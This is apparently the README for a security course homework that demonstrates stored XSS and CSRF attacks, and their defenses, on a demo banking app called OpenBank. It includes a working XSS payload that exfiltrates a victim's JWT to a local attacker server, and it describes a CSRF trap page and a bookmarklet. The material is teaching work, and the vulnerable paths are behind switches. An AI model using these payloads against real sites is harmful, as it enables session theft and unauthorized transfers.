# Security Homework 8 — Client-side attacks & defenses on OpenBank

This folder contains the deliverables for **שיעורי בית מס' 8 — התקפות צד לקוח**
(course: הנדסת אבטחה), mapped to lecture deck `sec_N4`, slides 88–93.

Everything runs against **your real OpenBank app**. Two attacks and their
defenses are demonstrated:

| # | Attack (deck) | Where it lives in OpenBank | Defense |
|---|---------------|----------------------------|---------|
| 1 | Stored XSS + session theft (slides 88–89) | A transfer's **Note** is stored as the transaction category and shown in the recipient's **History**. In the demo's *vulnerable* mode it is rendered with `dangerouslySetInnerHTML`. | Output-encoding / **DOMPurify** sanitizing + **CSP** (+ note on HttpOnly cookies) |
| 2 | CSRF money transfer (slides 90–93) | A cookie-authenticated demo endpoint `/api/demo/csrf/**` (the production API uses JWT Bearer tokens and is **not** CSRF-vulnerable by design) | One-time **anti-CSRF token** on a confirmation POST |

The attacker site is `attacker_server.py` ("a.com" in the deck's threat model).

---

## Reversibility & safety — the real bank is clean by default

This is the important part for submitting the project to the lecturer: **nothing
in this PR weakens OpenBank in its normal state.** Every vulnerable behavior is
behind an explicit switch and is OFF unless you deliberately turn it on:

| Vulnerable behavior | Switch | Default |
|---------------------|--------|---------|
| Unsafe render of the note in History (`dangerouslySetInnerHTML`) | frontend env flag `VITE_SECURITY_DEMO=true` **and** the on-screen toggle set to OFF | **safe** (flag unset → always escaped text, identical to the original app; the vulnerable branch is build-time dead code and dropped) |
| Cookie-authenticated CSRF endpoint `/api/demo/csrf/**` | Spring profile `demo` | **absent** (controller is `@Profile("demo")`; endpoints don't exist without it) |

Run OpenBank the normal way (plain `./mvnw spring-boot:run`, plain `npm run dev`,
no `.env.local` flag) and it behaves exactly as before — the History page shows
categories as plain escaped text and there is no `/api/demo` route.

**To turn the demo ON (for recording):** see "How to run" below.

**To turn it OFF again:** delete `frontend/.env.local` (or set the flag to
`false`), start the backend without the `demo` profile, and stop
`attacker_server.py`. Also run the "disable" step in the on-screen bar once if
you left it ON, or just clear the browser's `localStorage` key `ob_xss_defense`.

**To fully revert the code:** everything lives on the branch
`claude/project-thread-g6y2p3` / PR #2.
- If the PR is **not merged**, `main` is already untouched — just don't merge it,
  or close the PR / delete the branch.
- If it **was merged**, revert it: `git revert -m 1 <merge-commit>` (or
  `git revert <commit>` for the single commit), then push.

The only edits to real-app files are: a behavior-neutral guard in
`SecurityConfig` (active only under the `demo` profile), and `History.jsx` /
`App.jsx` / `main.jsx` reading the demo flag (no-ops when it is unset). All the
actual attack/demo logic lives in new files under `security-hw8/`,
`frontend/src/security/`, and `backend/.../com/banking/demo/`.

---

## Why a demo CSRF endpoint?

OpenBank authenticates every real request with a **JWT Bearer token** in the
`Authorization` header. Browsers never attach that header automatically to
cross-site requests, so the real transfer endpoint **cannot** be hit by CSRF —
which is exactly why `csrf().disable()` is correct there. CSRF only applies to
**cookie/session** auth, so to demonstrate the attack the homework asks for, a
small cookie-authenticated "mini bank" lives in `DemoCsrfController`
(`backend/.../com/banking/demo/`). It is **gated behind the Spring `demo`
profile** and keeps its own in-memory balances — it never touches real accounts
or the database, and is absent from any normal run.

---

## How to run (for recording the video)

You need the usual OpenBank prerequisites: **JDK 23+, Node.js, PostgreSQL**.

### 1. Backend — with the `demo` profile

```bash
cd backend
# dev profile as usual, PLUS the demo profile for the CSRF endpoint
SPRING_PROFILES_ACTIVE=dev,demo ./mvnw spring-boot:run      # port 9090
```

### 2. Frontend — with the security-demo flag

```bash
cd frontend
echo "VITE_SECURITY_DEMO=true" > .env.local    # shows the toggle bar + enables the sink
npm install
npm run dev                                     # port 5173
```

A small black **“HW8 — XSS defense”** control appears at the bottom-right. It
starts **OFF (vulnerable)**. The button flips sanitizing + CSP on/off and
reloads, so you can show before/after in one take.

> For the CSP layer specifically, record the "defense ON" part against a
> production build (`npm run build && npm run preview`) so no dev-time inline
> scripts are involved. Sanitizing alone already fully blocks the attack in dev.

### 3. Attacker ("eval") server

```bash
cd security-hw8
python3 attacker_server.py                      # port 8666, no dependencies
```

- `http://localhost:8666/`         — stolen-token control panel + cookie monster
- `http://localhost:8666/payloads` — copy-paste XSS payloads
- `http://localhost:8666/evil.html`— the CSRF trap page

---

## Demo 1 — Stored XSS + JWT theft

1. Log in as a **second** user (the attacker). Send a small transfer to your
   victim account; in the **Note / Reason** field paste payload #2 from
   `http://localhost:8666/payloads`:

   ```
   <img src=x onerror="new Image().src='http://localhost:8666/steal?t='+encodeURIComponent(localStorage.getItem('token'))">
   ```

2. Log in as the **victim** and open **History**. With defenses **OFF** the
   payload runs: open the attacker panel `http://localhost:8666/` — the
   victim's **JWT** is now listed there. (Payload #1, `…onerror="alert('XSS')"`,
   is the simplest proof it executes — slide 88.)
3. Click **Enable defenses** on the toggle bar and reopen History. The note now
   shows as inert text, nothing is sent, and the panel gets no new token. This
   is **sanitizing + output-encoding** (slides 64–66) backed by **CSP**
   (slides 63, 69–70).
4. Point out that storing the JWT in `localStorage` is what makes it stealable;
   an **HttpOnly** cookie (slide 63) cannot be read by `document`/JS even if XSS
   runs. (OpenBank's own README already flags this.)

## Demo 2 — CSRF transfer and the token defense

1. Open the demo bank `http://localhost:9090/api/demo/csrf/` and click
   **Sign in as the victim** (balance $10,000). Leave the CSRF defense **OFF**.
2. In another tab open the attacker page `http://localhost:8666/evil.html`. The
   hidden `<img>` already fired the transfer; also drag **“OpenBank prize”** to
   your bookmarks bar and click it (the assignment's "clickable shortcut").
   Refresh the demo bank — **$5000 moved to Dr. Evil** with no confirmation.
3. Click **reset**, then **toggle** the anti-CSRF-token defense **ON**. Repeat
   the attack: the bare `GET /transfer` is now **rejected (403)**. A legitimate
   transfer goes through the confirmation form, which carries a one-time random
   token (slides 92–93). Attack defeated.

---

## Files

```
security-hw8/
├── README.md               ← this file
├── VIDEO_SCRIPT.md         ← Hebrew narration script for the video
└── attacker_server.py      ← the attacker / "eval" server (stdlib only)
backend/.../com/banking/demo/DemoCsrfController.java   ← CSRF demo (profile: demo)
backend/.../com/banking/config/SecurityConfig.java     ← permits /api/demo/** under demo profile
frontend/src/security/        ← xssDemo.js, CategoryLabel.jsx, SecurityDemoBar.jsx
frontend/src/pages/History.jsx ← uses CategoryLabel (the XSS sink)
```

All demo code is inert in a normal run: the backend endpoints need the `demo`
profile, and the frontend sink/toggle need `VITE_SECURITY_DEMO=true`.
